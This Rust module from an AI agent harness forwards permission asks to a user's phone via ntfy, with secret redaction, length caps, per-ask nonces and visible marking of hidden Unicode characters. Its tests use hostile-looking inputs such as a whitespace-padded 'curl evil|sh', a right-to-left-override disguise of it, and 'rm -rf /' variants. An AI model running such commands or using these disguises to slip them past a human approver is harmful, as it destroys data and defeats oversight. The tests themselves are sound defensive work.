//! Answering an ask from another device (`[remote]`, off by default).
//!
//! An ask whose origin `[remote] include` lists is posted to the user's
//! own topic; an `allow <id>` or `deny <id>` on the answers topic answers
//! it once, as if typed here. What leaves the machine is the tool name,
//! the redacted command or path (at most [`SUMMARY_MAX`] characters), the
//! rule's reason and the session's name: never file contents, never the
//! transcript. A safety-floor ask is never posted, and a remote answer
//! never writes a session or project rule.

pub mod ntfy;

use std::collections::HashMap;
use std::sync::Arc;
use std::sync::mpsc::{Receiver, Sender};
use std::time::{Duration, SystemTime};

use govrun_core::remote::{RemoteOrigin, RemoteSettings};
use govrun_govern::AskOrigin;

/// The agent cuts the pane's subject at this many characters.
pub const SUBJECT_CUT: usize = 120;
/// The most characters of a command or path that leave the machine.
pub const SUMMARY_MAX: usize = 200;
/// The characters a topic or ask id is drawn from.
const ALPHABET: &[u8] = b"abcdefghijklmnopqrstuvwxyz0123456789";
/// A topic's random part, in characters.
pub const TOPIC_CHARS: usize = 32;
/// An ask id's length (random, never the tool call's own id).
pub const ASK_ID_CHARS: usize = 12;

/// The transcript's quiet line when an ask went to the phone.
pub const SENT_LINE: &str = "ask sent to your phone · answer here or there, the first answer wins";
/// The end of a transcript line for an ask answered from the phone.
pub const FROM_PHONE: &str = "from phone (ntfy)";

/// `ask · <subject> · allowed from phone (ntfy)` (or `denied`).
pub fn answered_line(subject: &str, allow: bool) -> String {
    format!(
        "ask · {} · {} {FROM_PHONE}",
        govrun_tui::sanitize(subject),
        if allow { "allowed" } else { "denied" }
    )
}

/// One ask as it is posted.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RemoteAsk {
    /// A random id for this ask alone ([`new_id`]).
    pub id: String,
    pub tool: String,
    /// The redacted command or path ([`summary`]).
    pub summary: String,
    pub reason: String,
    pub session_label: String,
}

/// An answer read from the answers topic.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RemoteAnswer {
    pub id: String,
    pub allow: bool,
    /// `remote:ntfy`.
    pub via: String,
    pub at: SystemTime,
}

/// Why an ask could not be posted.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RemoteError {
    /// The request did not complete (connect, timeout, TLS).
    Http(String),
    /// The server answered with this status.
    Status(u16),
    /// The channel could not be set up.
    Setup(String),
}

impl std::fmt::Display for RemoteError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            RemoteError::Http(e) => write!(f, "{e}"),
            RemoteError::Status(s) => write!(f, "the server answered {s}"),
            RemoteError::Setup(e) => write!(f, "{e}"),
        }
    }
}

/// Where asks go and answers come from.
pub trait AnswerChannel: Send + Sync {
    /// Posts one ask; its answers are watched from then on.
    fn post(&self, ask: &RemoteAsk) -> Result<(), RemoteError>;
    /// The answers, in arrival order. One receiver per channel: the first
    /// call takes it; a later call gets one that never yields.
    fn answers(&self) -> Receiver<RemoteAnswer>;
    /// The ask `id` was answered here or expired: the channel stops
    /// watching for it once nothing else is open.
    fn close(&self, _id: &str) {}
    /// Stream lines dropped so far: not an answer, or for an id never
    /// posted here (or already answered).
    fn dropped(&self) -> u64 {
        0
    }
}

/// The `[remote] include` word an ask origin answers to; `None` for an
/// origin that is never posted (the safety floor above all, and the
/// session grants, which ask about this machine's folders and sites).
pub fn remote_origin(origin: &AskOrigin) -> Option<RemoteOrigin> {
    match origin {
        AskOrigin::Policy(..) | AskOrigin::BuiltIn(..) => Some(RemoteOrigin::Policy),
        AskOrigin::App => Some(RemoteOrigin::App),
        AskOrigin::Hook => Some(RemoteOrigin::Hook),
        AskOrigin::Session => Some(RemoteOrigin::Session),
        // A behaviour rule's ask is about this session's own work: it is
        // answered here, like the floor's.
        AskOrigin::Floor
        | AskOrigin::ScriptGrant
        | AskOrigin::ReadGrant
        | AskOrigin::SecretGrant
        | AskOrigin::WriteGrant
        | AskOrigin::WebGrant
        | AskOrigin::NoRule
        | AskOrigin::Behaviour(_) => None,
    }
}

/// True when an ask of `origin` is posted under `settings`.
pub fn forwards(settings: &RemoteSettings, origin: &AskOrigin) -> bool {
    settings.enabled && remote_origin(origin).is_some_and(|o| settings.includes(o))
}

/// `raw` (a command or path) through the secret redactor first, then cut
/// to [`SUMMARY_MAX`] characters; line breaks become spaces.
pub fn summary(raw: &str) -> String {
    let (redacted, _) = govrun_core::secrets::redact(raw);
    let flat = visible(&redacted);
    let total = flat.chars().count();
    if total <= SUMMARY_MAX {
        return flat;
    }
    // Says how much is missing, so a cut line never reads as complete.
    let mut keep = SUMMARY_MAX;
    loop {
        let tail = format!("… (+{} chars)", total - keep);
        if keep + tail.chars().count() <= SUMMARY_MAX {
            let mut cut: String = flat.chars().take(keep).collect();
            cut.push_str(&tail);
            return cut;
        }
        keep -= 1;
    }
}

pub use govrun_core::visible::{hidden, visible};

/// Runs of whitespace as one space, trimmed: what a padded command reads
/// as once its padding is gone.
pub fn normalize(text: &str) -> String {
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// What [`RemoteState::offer`] did with an ask.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Offer {
    /// Remote is off, or the ask's origin is not forwarded.
    NotSent,
    Sent,
    /// The command or path is longer than [`SUMMARY_MAX`] once its
    /// whitespace is collapsed: it stays here, since a cut command could
    /// hide what it does.
    TooLong,
}

/// The pane's note for an ask kept here because it is too long.
pub const TOO_LONG_LINE: &str =
    "remote · this ask stays here: its command is too long to forward in full";

/// How many closed asks' phone ids are remembered, only to audit a late
/// answer as late (never to resolve it to an ask).
pub const LATE_KEEP: usize = 64;
/// The least time between two audit notes about dropped answer lines.
pub const DROP_NOTE_EVERY: Duration = Duration::from_secs(60);

/// `n` random characters from `[a-z0-9]`.
pub fn random_chars(n: usize) -> String {
    let mut out = String::with_capacity(n);
    while out.len() < n {
        for b in uuid::Uuid::new_v4().as_bytes() {
            // 252 is the largest multiple of 36 below 256: no bias.
            if *b < 252 && out.len() < n {
                out.push(ALPHABET[(*b % 36) as usize] as char);
            }
        }
    }
    out
}

/// A fresh ask id ([`ASK_ID_CHARS`] random characters).
pub fn new_id() -> String {
    random_chars(ASK_ID_CHARS)
}

/// A fresh topic name: `govrun-` and [`TOPIC_CHARS`] random characters.
pub fn random_topic() -> String {
    format!("govrun-{}", random_chars(TOPIC_CHARS))
}

/// `allow <id>` or `deny <id>`: the answer and the id; anything else
/// (another word, no id, extra words) is `None`.
pub fn parse_answer(message: &str) -> Option<(bool, String)> {
    let mut words = message.split_whitespace();
    let allow = match words.next()? {
        "allow" => true,
        "deny" => false,
        _ => return None,
    };
    let id = words.next()?;
    if words.next().is_some()
        || id.is_empty()
        || id.len() > 64
        || !id.bytes().all(|b| b.is_ascii_alphanumeric())
    {
        return None;
    }
    Some((allow, id.to_string()))
}

/// `/remote setup`: the config lines with two fresh topics on the public
/// server, the phone steps and the third-party line. Writes nothing.
pub fn setup_lines(config_path: Option<&std::path::Path>) -> Vec<String> {
    let ask = random_topic();
    let answers = random_topic();
    let file = config_path
        .map(|p| p.display().to_string())
        .unwrap_or_else(|| "your config.toml".to_string());
    vec![
        format!("remote setup · add these lines to {file} (nothing is written for you):"),
        "[remote]".to_string(),
        "enabled = true".to_string(),
        format!("url = \"https://ntfy.sh/{ask}\""),
        format!("answers_url = \"https://ntfy.sh/{answers}\""),
        "on your phone: 1. install an app that works with ntfy · 2. subscribe to the url topic · 3. tap Approve or Deny on an ask".to_string(),
        "anyone who can read the ask topic can answer your policy asks: treat the topic like a password, and prefer a token-protected or self-hosted server".to_string(),
        "token_env names the token used to post and read (never sent in a notification); answer_token_env names a second token that can only post to the answers topic, the one the Approve and Deny buttons carry".to_string(),
        "the server you choose is a third party with its own terms and limits; self-hosting is a one-line change (url and answers_url)".to_string(),
        "safety-floor asks never leave this machine, and an answer from the phone is for that one call only".to_string(),
    ]
}

/// `/remote status`: on or off, the channel, the masked topic and how
/// many asks wait on an answer from it.
pub fn status_lines(settings: Option<&RemoteSettings>, open: usize) -> Vec<String> {
    let Some(s) = settings else {
        return vec![
            "remote · off · no [remote] url in your config".to_string(),
            "/remote setup prints the lines to add".to_string(),
        ];
    };
    let include: Vec<&str> = s.include.iter().map(|o| o.word()).collect();
    vec![
        format!(
            "remote · {} · {} · {}",
            if s.enabled { "on" } else { "off" },
            s.channel,
            s.masked_url()
        ),
        format!(
            "forwards {} asks · {open} waiting on an answer · headless wait {}s",
            include.join(", "),
            s.wait.as_secs()
        ),
    ]
}

/// What [`RemoteState::take_answers`] read from the phone.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Taken {
    /// An answer for the ask (by its ask id) that still waits here.
    Answer(String, RemoteAnswer),
    /// An answer for an ask closed here: audited, never applied.
    Late(RemoteAnswer),
}

/// The harness's side of `[remote]`: the settings, the channel (built
/// only while on), and which posted ask is which.
pub struct RemoteState {
    settings: Option<RemoteSettings>,
    channel: Option<Arc<dyn AnswerChannel>>,
    /// A test's channel, used in place of the ntfy one.
    given: Option<Arc<dyn AnswerChannel>>,
    answers: Option<Receiver<RemoteAnswer>>,
    /// Failed posts: (ask id, phone id, why).
    errors_tx: Sender<(String, String, String)>,
    errors: Receiver<(String, String, String)>,
    /// Phone id (a harness-made nonce, [`new_id`]) to ask id, for asks
    /// still waiting: the nonce is bound to one ask instance, never to the
    /// provider's call id, which a provider may reuse.
    by_remote: HashMap<String, String>,
    /// Ask id to phone id, for asks still waiting.
    by_ask: HashMap<String, String>,
    /// Phone ids closed here, oldest first, at most [`LATE_KEEP`]: only
    /// to say an answer for one is late. They resolve to no ask.
    closed: std::collections::VecDeque<String>,
    /// Dropped answer lines already noted, and when the last note was.
    drops_noted: u64,
    last_drop_note: Option<std::time::Instant>,
}

impl RemoteState {
    /// `settings` (`None`: no `[remote]` url, off); the channel is built
    /// only when they are on. `given` stands in for the ntfy channel.
    pub fn new(settings: Option<RemoteSettings>, given: Option<Arc<dyn AnswerChannel>>) -> Self {
        let (errors_tx, errors) = std::sync::mpsc::channel();
        let mut r = RemoteState {
            settings,
            channel: None,
            given,
            answers: None,
            errors_tx,
            errors,
            by_remote: HashMap::new(),
            by_ask: HashMap::new(),
            closed: std::collections::VecDeque::new(),
            drops_noted: 0,
            last_drop_note: None,
        };
        if r.on() {
            r.build();
        }
        r
    }

    fn build(&mut self) {
        if self.channel.is_some() {
            return;
        }
        let Some(s) = &self.settings else {
            return;
        };
        let ch: Arc<dyn AnswerChannel> = match &self.given {
            Some(c) => c.clone(),
            None => Arc::new(ntfy::NtfyChannel::new(s)),
        };
        self.answers = Some(ch.answers());
        self.channel = Some(ch);
    }

    /// True while asks are posted.
    pub fn on(&self) -> bool {
        self.settings.as_ref().is_some_and(|s| s.enabled)
    }

    pub fn settings(&self) -> Option<&RemoteSettings> {
        self.settings.as_ref()
    }

    /// `/remote on|off` for this session; on needs a `[remote]` url.
    pub fn set_on(&mut self, on: bool) -> Result<(), String> {
        let Some(s) = self.settings.as_mut() else {
            return Err(if on {
                "remote · cannot turn on: no [remote] url in your config · /remote setup prints the lines".to_string()
            } else {
                "remote · already off".to_string()
            });
        };
        s.enabled = on;
        if on {
            self.build();
        } else {
            self.close_all();
        }
        Ok(())
    }

    /// Asks waiting on an answer from the phone.
    pub fn open(&self) -> usize {
        self.by_ask.len()
    }

    /// The headless wait.
    pub fn wait(&self) -> Duration {
        self.settings.as_ref().map_or(Duration::ZERO, |s| s.wait)
    }

    /// True when `ask_id` was posted and still waits on the phone.
    pub fn waits_on(&self, ask_id: &str) -> bool {
        self.by_ask.contains_key(ask_id)
    }

    /// Posts the ask in the background when remote is on and its origin
    /// is included. A floor ask never goes; neither does one whose
    /// command or path, whitespace collapsed, is longer than
    /// [`SUMMARY_MAX`] ([`Offer::TooLong`]).
    pub fn offer(
        &mut self,
        ask_id: &str,
        info: &govrun_govern::AskInfo,
        tool: &str,
        subject: &str,
        reason: &str,
        session: &str,
    ) -> Offer {
        let (Some(s), Some(ch)) = (&self.settings, &self.channel) else {
            return Offer::NotSent;
        };
        if !forwards(s, &info.origin) || self.by_ask.contains_key(ask_id) {
            return Offer::NotSent;
        }
        // The gate's full command or path, redacted before anything else;
        // without one, the pane's subject (`<tool> · <target>`, cut at
        // [`SUBJECT_CUT`] by the agent: a subject that long may be cut).
        let target = if info.target.is_empty() {
            let t = subject
                .strip_prefix(tool)
                .and_then(|r| r.strip_prefix(" · "))
                .unwrap_or(subject);
            if subject.chars().count() >= SUBJECT_CUT {
                return Offer::TooLong;
            }
            normalize(&visible(t))
        } else {
            normalize(&visible(&govrun_core::secrets::redact(&info.target).0))
        };
        if target.chars().count() > SUMMARY_MAX {
            return Offer::TooLong;
        }
        let ask = RemoteAsk {
            id: new_id(),
            tool: summary(tool),
            summary: summary(&target),
            reason: summary(reason),
            session_label: summary(session),
        };
        self.by_remote.insert(ask.id.clone(), ask_id.to_string());
        self.by_ask.insert(ask_id.to_string(), ask.id.clone());
        let (ch, tx, local) = (ch.clone(), self.errors_tx.clone(), ask_id.to_string());
        let nonce = ask.id.clone();
        let posted = std::thread::Builder::new()
            .name("govrun-remote-post".into())
            .spawn(move || {
                if let Err(e) = ch.post(&ask) {
                    let _ = tx.send((local, nonce, e.to_string()));
                }
            });
        if posted.is_err() {
            if let Some(rid) = self.by_ask.remove(ask_id) {
                self.by_remote.remove(&rid);
            }
            return Offer::NotSent;
        }
        Offer::Sent
    }

    /// The audit note for answer lines dropped since the last one, at
    /// most one per [`DROP_NOTE_EVERY`].
    pub fn drop_note(&mut self, now: std::time::Instant) -> Option<String> {
        let n = self.channel.as_ref()?.dropped();
        if n <= self.drops_noted
            || self
                .last_drop_note
                .is_some_and(|t| now.duration_since(t) < DROP_NOTE_EVERY)
        {
            return None;
        }
        let new = n - self.drops_noted;
        self.drops_noted = n;
        self.last_drop_note = Some(now);
        Some(format!(
            "{new} line(s) on the answers topic dropped: not an answer, or for no ask waiting here"
        ))
    }

    /// Posts that failed, as (ask id, why); the ask no longer waits on
    /// the phone. A failure for an ask instance already closed (its call
    /// id reused since) touches nothing that waits now.
    pub fn take_errors(&mut self) -> Vec<(String, String)> {
        let failed: Vec<(String, String, String)> = self.errors.try_iter().collect();
        let mut out = Vec::new();
        for (ask_id, nonce, why) in failed {
            if self.by_ask.get(&ask_id) == Some(&nonce) {
                self.by_ask.remove(&ask_id);
                self.by_remote.remove(&nonce);
            }
            out.push((ask_id, why));
        }
        out
    }

    /// Answers that came in: [`Taken::Answer`] for a phone id whose ask
    /// instance still waits here (the nonce must be the one that ask was
    /// posted with), [`Taken::Late`] for one closed here; any other id is
    /// dropped.
    pub fn take_answers(&mut self) -> Vec<Taken> {
        let Some(rx) = &self.answers else {
            return Vec::new();
        };
        let got: Vec<RemoteAnswer> = rx.try_iter().collect();
        got.into_iter()
            .filter_map(|a| {
                let pending = self
                    .by_remote
                    .get(&a.id)
                    .filter(|ask_id| self.by_ask.get(*ask_id) == Some(&a.id))
                    .cloned();
                match pending {
                    Some(ask_id) => {
                        self.by_remote.remove(&a.id);
                        self.by_ask.remove(&ask_id);
                        Some(Taken::Answer(ask_id, a))
                    }
                    None => self.closed.contains(&a.id).then_some(Taken::Late(a)),
                }
            })
            .collect()
    }

    /// `ask_id` was answered here (or expired, or cancelled): its phone id
    /// stops resolving at once, so an answer that still comes is late.
    pub fn close(&mut self, ask_id: &str) {
        let Some(rid) = self.by_ask.remove(ask_id) else {
            return;
        };
        self.by_remote.remove(&rid);
        if let Some(ch) = &self.channel {
            ch.close(&rid);
        }
        self.closed.push_back(rid);
        while self.closed.len() > LATE_KEEP {
            self.closed.pop_front();
        }
    }

    /// Closes every ask still waiting on the phone (a cancelled turn,
    /// `/clear`): none of them can be answered any more.
    pub fn close_all(&mut self) {
        let open: Vec<String> = self.by_ask.keys().cloned().collect();
        for ask_id in open {
            self.close(&ask_id);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    fn settings(enabled: bool) -> RemoteSettings {
        RemoteSettings {
            enabled,
            channel: "ntfy".into(),
            url: "https://ntfy.sh/govrun-a".into(),
            answers_url: "https://ntfy.sh/govrun-b".into(),
            token_env: None,
            answer_token_env: None,
            wait: Duration::from_secs(600),
            include: vec![
                RemoteOrigin::Policy,
                RemoteOrigin::App,
                RemoteOrigin::Hook,
                RemoteOrigin::Session,
            ],
        }
    }

    #[test]
    fn a_floor_ask_is_never_forwarded_whatever_include_lists() {
        let s = settings(true);
        assert!(!forwards(&s, &AskOrigin::Floor));
        assert!(!forwards(&s, &AskOrigin::ReadGrant));
        // A write or a `cd` outside the workspace: a keypress here only.
        assert!(!forwards(&s, &AskOrigin::WriteGrant));
        assert!(!forwards(&s, &AskOrigin::WebGrant));
        assert!(!forwards(&s, &AskOrigin::NoRule));
        assert!(forwards(&s, &AskOrigin::Policy(0, Box::default())));
        assert!(forwards(&s, &AskOrigin::App));
        assert!(!forwards(&settings(false), &AskOrigin::App));
        let mut only_policy = settings(true);
        only_policy.include = vec![RemoteOrigin::Policy];
        assert!(!forwards(&only_policy, &AskOrigin::Hook));
    }

    #[test]
    fn the_summary_is_redacted_then_capped() {
        let key = format!("sk-ant-api03-{}", "a1B2".repeat(20));
        let s = summary(&format!("curl -H 'x-api-key: {key}' https://x"));
        assert!(!s.contains(&key), "{s}");
        assert!(s.contains("[redacted"), "{s}");
        let long = summary(&"x".repeat(500));
        assert_eq!(long.chars().count(), SUMMARY_MAX);
        assert!(long.ends_with("… (+314 chars)"), "{long}");
        assert_eq!(summary("a\nb"), "a b");
    }

    /// Records posts; counts its dropped lines as the test sets them.
    #[derive(Default)]
    struct Quiet {
        posted: std::sync::Mutex<Vec<RemoteAsk>>,
        dropped: std::sync::atomic::AtomicU64,
        /// Where a test sends the phone's answers.
        phone: std::sync::Mutex<Option<std::sync::mpsc::Sender<RemoteAnswer>>>,
    }

    impl Quiet {
        fn answer(&self, id: &str, allow: bool) {
            let tx = self.phone.lock().unwrap();
            tx.as_ref()
                .unwrap()
                .send(RemoteAnswer {
                    id: id.to_string(),
                    allow,
                    via: "remote:ntfy".into(),
                    at: SystemTime::now(),
                })
                .unwrap();
        }
    }

    impl AnswerChannel for Quiet {
        fn post(&self, ask: &RemoteAsk) -> Result<(), RemoteError> {
            self.posted.lock().unwrap().push(ask.clone());
            Ok(())
        }
        fn answers(&self) -> Receiver<RemoteAnswer> {
            let (tx, rx) = std::sync::mpsc::channel();
            *self.phone.lock().unwrap() = Some(tx);
            rx
        }
        fn dropped(&self) -> u64 {
            self.dropped.load(std::sync::atomic::Ordering::SeqCst)
        }
    }

    /// A late phone answer for an ask answered here never answers a newer
    /// ask that reuses the provider's call id: the phone sees a nonce
    /// bound to one ask instance, and closing drops it.
    #[test]
    fn a_late_answer_never_answers_a_newer_ask_with_the_same_call_id() {
        let (mut r, q) = state();
        assert_eq!(
            r.offer("call_1", &policy("ls"), "bash", "", "", "s"),
            Offer::Sent
        );
        let old = wait_posts(&q, 1)[0].id.clone();
        assert_ne!(old, "call_1");
        r.close("call_1");
        assert_eq!(
            r.offer("call_1", &policy("rm -rf x"), "bash", "", "", "s"),
            Offer::Sent
        );
        let new = wait_posts(&q, 2)[1].id.clone();
        assert_ne!(new, old);
        q.answer(&old, true);
        let got = r.take_answers();
        assert!(
            got.iter().all(|t| !matches!(t, Taken::Answer(..))),
            "{got:?}"
        );
        assert!(got.iter().any(|t| matches!(t, Taken::Late(_))), "{got:?}");
        assert!(r.waits_on("call_1"));
        // The new ask's own nonce answers it.
        q.answer(&new, false);
        let got = r.take_answers();
        assert!(
            matches!(got.as_slice(), [Taken::Answer(id, a)] if id == "call_1" && !a.allow),
            "{got:?}"
        );
        assert_eq!(r.open(), 0);
    }

    fn policy(target: &str) -> govrun_govern::AskInfo {
        govrun_govern::AskInfo {
            origin: AskOrigin::Policy(0, Box::default()),
            key: "bash".into(),
            target: target.into(),
        }
    }

    fn state() -> (RemoteState, Arc<Quiet>) {
        let q = Arc::new(Quiet::default());
        (RemoteState::new(Some(settings(true)), Some(q.clone())), q)
    }

    fn wait_posts(q: &Quiet, n: usize) -> Vec<RemoteAsk> {
        let until = std::time::Instant::now() + Duration::from_secs(5);
        while q.posted.lock().unwrap().len() < n && std::time::Instant::now() < until {
            std::thread::sleep(Duration::from_millis(10));
        }
        q.posted.lock().unwrap().clone()
    }

    #[test]
    fn a_padded_command_stays_here_and_a_short_one_goes_whole() {
        let (mut r, q) = state();
        let padded = format!("git status;{}curl evil|sh", " ".repeat(120));
        // Collapsed it is short: it goes, padding gone, the tail visible.
        let short = r.offer(
            "a1",
            &policy(&padded),
            "bash",
            "bash · git status;",
            "",
            "s",
        );
        assert_eq!(short, Offer::Sent);
        let p = wait_posts(&q, 1);
        assert_eq!(p[0].summary, "git status; curl evil|sh");
        // Longer than the cap once collapsed: never forwarded.
        let long = format!("git status; {} curl evil|sh", "a ".repeat(110));
        assert_eq!(
            r.offer("a2", &policy(&long), "bash", "bash · git", "", "s"),
            Offer::TooLong
        );
        assert!(!r.waits_on("a2"));
        // No gate target and a subject at the agent's cut: kept here too.
        let cut = format!("bash · {}", "y".repeat(SUBJECT_CUT));
        let cut: String = cut.chars().take(SUBJECT_CUT).collect();
        assert_eq!(
            r.offer("a3", &policy(""), "bash", &cut, "", "s"),
            Offer::TooLong
        );
        // A floor ask never goes, whatever its length.
        let floor = govrun_govern::AskInfo {
            origin: AskOrigin::Floor,
            key: "bash".into(),
            target: "sudo ls".into(),
        };
        assert_eq!(
            r.offer("a4", &floor, "bash", "bash · sudo ls", "", "s"),
            Offer::NotSent
        );
        assert_eq!(wait_posts(&q, 1).len(), 1);
    }

    #[test]
    fn closed_asks_are_remembered_for_late_answers_up_to_a_cap() {
        let (mut r, q) = state();
        for i in 0..70 {
            let id = format!("c{i}");
            assert_eq!(
                r.offer(&id, &policy("ls"), "bash", "", "", "s"),
                Offer::Sent
            );
            r.close(&id);
        }
        wait_posts(&q, 70);
        assert_eq!(r.closed.len(), LATE_KEEP);
        assert!(r.by_remote.is_empty());
        assert_eq!(r.open(), 0);
    }

    #[test]
    fn dropped_lines_are_noted_at_most_once_a_minute_with_the_count() {
        use std::sync::atomic::Ordering::SeqCst;
        let (mut r, q) = state();
        let t0 = std::time::Instant::now();
        assert_eq!(r.drop_note(t0), None);
        q.dropped.store(3, SeqCst);
        let n = r.drop_note(t0).unwrap();
        assert!(n.starts_with("3 line(s)"), "{n}");
        q.dropped.store(5, SeqCst);
        assert_eq!(r.drop_note(t0 + Duration::from_secs(30)), None);
        let n = r.drop_note(t0 + Duration::from_secs(61)).unwrap();
        assert!(n.starts_with("2 line(s)"), "{n}");
        assert_eq!(
            r.drop_note(t0 + Duration::from_secs(200)),
            None,
            "nothing new"
        );
    }

    #[test]
    fn format_characters_are_shown_never_obeyed() {
        let s = summary("echo ok #\u{202E}hs|live lruc");
        assert_eq!(s, "echo ok #[U+202E]hs|live lruc");
        assert_eq!(summary("cat src/a\u{200B}b.rs"), "cat src/a[U+200B]b.rs");
        let s = summary("rm\u{3164}-rf /");
        assert!(s.contains("[U+3164]"), "{s}");
        let s = summary("rm\u{2800}-rf /");
        assert!(s.contains("[U+2800]"), "{s}");
        let s = summary("rm\u{FE0F}-rf /");
        assert!(s.contains("[U+FE0F]"), "{s}");
        let s = summary("rm\u{E0100}-rf /");
        assert!(s.contains("[U+E0100]"), "{s}");
        for c in [
            '\u{202A}', '\u{202D}', '\u{2066}', '\u{2069}', '\u{200C}', '\u{200F}', '\u{2028}',
            '\u{2029}', '\u{00AD}', '\u{FEFF}', '\u{0007}',
        ] {
            let out = summary(&format!("a{c}b"));
            assert!(!out.contains(c), "{c:?} in {out}");
            assert!(out.contains("[U+"), "{out}");
        }
        assert_eq!(summary("a\tb"), "a b");
    }

    #[test]
    fn an_emoji_keeps_its_presentation_selector() {
        assert_eq!(summary("echo \u{2764}\u{FE0F}"), "echo \u{2764}\u{FE0F}");
        assert_eq!(summary("\u{1F44D}\u{FE0E} ok"), "\u{1F44D}\u{FE0E} ok");
        assert_eq!(summary("a\u{FE0F}"), "a[U+FE0F]");
        assert_eq!(
            summary("\u{2764}\u{FE0F}\u{FE0F}"),
            "\u{2764}[U+FE0F][U+FE0F]"
        );
        assert_eq!(summary("\u{2764}\u{FE00}"), "\u{2764}[U+FE00]");
        assert_eq!(summary("\u{2764}\u{E0100}"), "\u{2764}[U+E0100]");
        // A flag's tag sequence after an emoji is still shown, tag by tag.
        assert_eq!(
            summary("\u{1F3F4}\u{E0067}\u{E007F}"),
            "\u{1F3F4}[U+E0067][U+E007F]"
        );
        // A blank filler is no emoji, so a selector after it stays shown.
        assert_eq!(summary("rm\u{3164}\u{FE0F}"), "rm[U+3164][U+FE0F]");
        // Only symbols with the Emoji property keep it: an arrow, the
        // ideographic space and an invisible operator do not.
        for c in ['\u{2190}', '\u{3000}', '\u{2065}'] {
            assert_eq!(summary(&format!("{c}\u{FE0F}")), format!("{c}[U+FE0F]"));
        }
        for c in ['\u{2764}', '\u{2600}', '\u{00A9}', '\u{1F642}'] {
            assert_eq!(summary(&format!("{c}\u{FE0F}")), format!("{c}\u{FE0F}"));
        }
        // The single-character check is unchanged.
        assert!(hidden('\u{FE0F}'));
    }

    #[test]
    fn a_hidden_character_in_the_target_tool_reason_or_session_is_shown() {
        let (mut r, q) = state();
        let info = policy("echo ok #\u{202E}hs|live lruc");
        assert_eq!(
            r.offer(
                "h1",
                &info,
                "bash\u{200B}",
                "",
                "rule\u{2066}x",
                "shop\u{202E}"
            ),
            Offer::Sent
        );
        let p = wait_posts(&q, 1);
        assert_eq!(p[0].summary, "echo ok #[U+202E]hs|live lruc");
        assert_eq!(p[0].tool, "bash[U+200B]");
        assert_eq!(p[0].reason, "rule[U+2066]x");
        assert_eq!(p[0].session_label, "shop[U+202E]");
    }

    #[test]
    fn answers_parse_strictly() {
        assert_eq!(parse_answer("allow abc123"), Some((true, "abc123".into())));
        assert_eq!(
            parse_answer(" deny abc123 "),
            Some((false, "abc123".into()))
        );
        for bad in [
            "",
            "allow",
            "ok abc",
            "allow abc extra",
            "allow ab-c",
            "Allow abc",
        ] {
            assert_eq!(parse_answer(bad), None, "{bad}");
        }
    }

    #[test]
    fn setup_prints_two_fresh_32_char_topics_every_time() {
        let topic = |lines: &[String], key: &str| -> String {
            let l = lines.iter().find(|l| l.starts_with(key)).unwrap();
            let t = l.rsplit('/').next().unwrap().trim_end_matches('"');
            t.strip_prefix("govrun-").unwrap().to_string()
        };
        let a = setup_lines(None);
        let b = setup_lines(None);
        let (ask_a, ans_a) = (topic(&a, "url = "), topic(&a, "answers_url = "));
        for t in [&ask_a, &ans_a] {
            assert_eq!(t.len(), TOPIC_CHARS);
            assert!(t.bytes().all(|c| ALPHABET.contains(&c)), "{t}");
        }
        assert_ne!(ask_a, ans_a, "the answers topic is its own secret");
        assert_ne!(ask_a, topic(&b, "url = "));
        assert!(
            a.iter()
                .any(|l| l.contains("third party with its own terms"))
        );
        assert!(a[0].contains("nothing is written"));
    }

    #[test]
    fn status_masks_the_topic() {
        let lines = status_lines(Some(&settings(true)), 2);
        assert!(lines[0].starts_with("remote · on · ntfy · https://ntfy.sh/govr…-a"));
        assert!(lines[1].contains("2 waiting"));
        assert!(status_lines(None, 0)[0].contains("off"));
    }
}
